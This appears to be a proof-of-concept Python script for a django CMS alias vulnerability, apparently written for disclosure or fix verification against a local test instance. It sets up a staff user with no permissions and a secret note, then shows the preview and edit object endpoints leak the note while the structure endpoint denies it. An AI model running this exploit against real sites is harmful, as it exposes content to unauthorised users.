"""Proof: alias content is readable by a staff user with no permissions through the
preview/edit object endpoints, although the fixed structure endpoint denies the same object.
usage: python3 -I proof.py http://127.0.0.1:8000"""
import html, http.cookiejar, re, secrets, sys, urllib.error, urllib.parse, urllib.request

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:8000"
ADMIN_USER, ADMIN_PW = "siteadmin", "Local-test-only-0001!"
TAG = secrets.token_hex(4)
LOW_USER, LOW_PW = f"lowstaff_{TAG}", "Lowstaff-pw-" + secrets.token_hex(6)
MARKER = f"PROOF-SECRET-{secrets.token_hex(8)}"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


class Client:
    def __init__(self):
        self.jar = http.cookiejar.CookieJar()
        self.op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.jar), NoRedirect)

    def csrf(self):
        return next((c.value for c in self.jar if c.name == "csrftoken"), "")

    def req(self, method, path, data=None, headers=None):
        url = path if path.startswith("http") else BASE + path
        body = None
        h = {"Referer": url}
        h.update(headers or {})
        if data is not None:
            body = urllib.parse.urlencode(data, doseq=True).encode()
            h["Content-Type"] = "application/x-www-form-urlencoded"
            h["X-CSRFToken"] = self.csrf()
        r = urllib.request.Request(url, data=body, method=method, headers=h)
        try:
            resp = self.op.open(r, timeout=30)
        except urllib.error.HTTPError as e:
            resp = e
        return resp.status if hasattr(resp, "status") else resp.code, resp.read().decode("utf-8", "replace"), resp.headers

    def get(self, path):
        return self.req("GET", path)

    def post(self, path, data):
        return self.req("POST", path, data)

    def login(self, user, pw):
        self.get("/en/admin/login/")
        st, _, h = self.post("/en/admin/login/", {"csrfmiddlewaretoken": self.csrf(), "username": user,
                                                 "password": pw, "next": "/en/admin/"})
        if st != 302:
            raise SystemExit(f"login failed for {user}: {st}")


def form_fields(page):
    """Collect current values of a Django admin form (inputs, selects, textareas)."""
    data = {}
    for m in re.finditer(r"<input\b[^>]*>", page):
        tag = m.group(0)
        name = re.search(r'name="([^"]*)"', tag)
        if not name:
            continue
        typ = (re.search(r'type="([^"]*)"', tag) or [None, "text"])[1]
        val = re.search(r'value="([^"]*)"', tag)
        val = html.unescape(val.group(1)) if val else ""
        if typ == "submit":
            continue
        if typ == "checkbox":
            if "checked" in tag:
                data.setdefault(name.group(1), []).append(val or "on")
            continue
        data.setdefault(name.group(1), []).append(val)
    for m in re.finditer(r'<select\b[^>]*name="([^"]*)"[^>]*>(.*?)</select>', page, re.S):
        sel = re.findall(r'<option[^>]*value="([^"]*)"[^>]*selected', m.group(2))
        data[m.group(1)] = sel
    for m in re.finditer(r'<textarea\b[^>]*name="([^"]*)"[^>]*>(.*?)</textarea>', page, re.S):
        data[m.group(1)] = [html.unescape(m.group(2)).lstrip("\n")]
    return data


def fail(msg):
    print("FAIL:", msg)
    sys.exit(1)


def main():
    admin = Client()
    admin.login(ADMIN_USER, ADMIN_PW)

    # 1. a staff user with no permissions at all
    st, page, _ = admin.get("/en/admin/auth/user/add/")
    d = form_fields(page)
    d.update({"username": [LOW_USER], "password1": [LOW_PW], "password2": [LOW_PW], "usable_password": ["true"]})
    st, _, h = admin.post("/en/admin/auth/user/add/", d)
    m = re.search(r"/auth/user/(\d+)/change/", h.get("Location", "") or "")
    if st != 302 or not m:
        fail(f"could not create user ({st})")
    uid = m.group(1)
    st, page, _ = admin.get(f"/en/admin/auth/user/{uid}/change/")
    d = form_fields(page)
    d["is_staff"] = ["on"]
    d["is_active"] = ["on"]
    d.pop("is_superuser", None)
    d["groups"] = []
    d["user_permissions"] = []
    st, _, _ = admin.post(f"/en/admin/auth/user/{uid}/change/", d)
    if st != 302:
        fail(f"could not make user staff ({st})")

    # 2. an alias holding a secret note
    st, page, _ = admin.get("/en/admin/djangocms_alias/category/add/?language=en")
    d = form_fields(page)
    d["name"] = [f"ProofCat {TAG}"]
    st, _, h = admin.post("/en/admin/djangocms_alias/category/add/?language=en", d)
    m = re.search(r"/category/(\d+)/", h.get("Location", "") or "")
    if st != 302:
        fail(f"could not create category ({st})")
    st, page, _ = admin.get("/en/admin/djangocms_alias/category/")
    cat_ids = re.findall(r"/djangocms_alias/category/(\d+)/change/", page)
    cat_id = m.group(1) if m else max(cat_ids, key=int)

    st, page, _ = admin.get("/en/admin/djangocms_alias/alias/add/?language=en")
    d = form_fields(page)
    d.update({"content__name": [f"Proof alias {TAG}"], "category": [cat_id], "content__language": ["en"]})
    d.pop("site", None)
    st, _, h = admin.post("/en/admin/djangocms_alias/alias/add/?language=en", d)
    if st != 302:
        fail(f"could not create alias ({st})")
    st, page, _ = admin.get(f"/en/admin/djangocms_alias/alias/?category={cat_id}")
    prev = re.search(r"/en/admin/cms/placeholder/object/(\d+)/preview/(\d+)/", page)
    if not prev:
        fail("alias content preview link not found")
    ct_id, ac_id = prev.group(1), prev.group(2)
    obj = f"/en/admin/cms/placeholder/object/{ct_id}"

    st, page, _ = admin.get(f"{obj}/structure/{ac_id}/")
    m = re.search(r'"placeholder_id":\s*"(\d+)"', page) or re.search(r'data-cms-placeholder="(\d+)"', page)
    if st != 200 or not m:
        fail(f"admin could not read structure ({st})")
    ph_id = m.group(1)
    q = urllib.parse.urlencode({"placeholder_id": ph_id, "plugin_type": "NotePlugin",
                                "plugin_language": "en", "plugin_position": 1})
    st, page, _ = admin.get(f"/en/admin/cms/placeholder/add-plugin/?{q}")
    d = form_fields(page)
    d["body"] = [MARKER]
    st, _, _ = admin.post(f"/en/admin/cms/placeholder/add-plugin/?{q}", d)
    st, page, _ = admin.get(f"{obj}/preview/{ac_id}/")
    if MARKER not in page:
        fail("secret note was not added to the alias")
    print(f"setup: user {LOW_USER} (staff, no permissions); AliasContent ct={ct_id} id={ac_id} holds {MARKER}")

    # 3. control: the permission rules deny the low user
    low = Client()
    low.login(LOW_USER, LOW_PW)
    st_list, _, _ = low.get("/en/admin/djangocms_alias/alias/")
    st_struct, body_struct, _ = low.get(f"{obj}/structure/{ac_id}/")
    print(f"control: alias changelist -> {st_list}; fixed structure endpoint -> {st_struct}")
    if st_list not in (403, 302) or st_struct != 404 or MARKER in body_struct:
        fail("control did not hold (rule not enforced), cannot demonstrate the gap")

    # 4. gap: neighbouring object preview/edit endpoints render the same object without a check
    leaked = []
    for ep in ("preview", "edit"):
        st, body, _ = low.get(f"{obj}/{ep}/{ac_id}/")
        hit = MARKER in body
        print(f"gap: {ep} endpoint -> {st}, secret disclosed: {hit}")
        if st == 200 and hit:
            leaked.append(ep)
    if not leaked:
        fail("gap not shown")
    print("PROOF: OK")
    sys.exit(0)


if __name__ == "__main__":
    main()
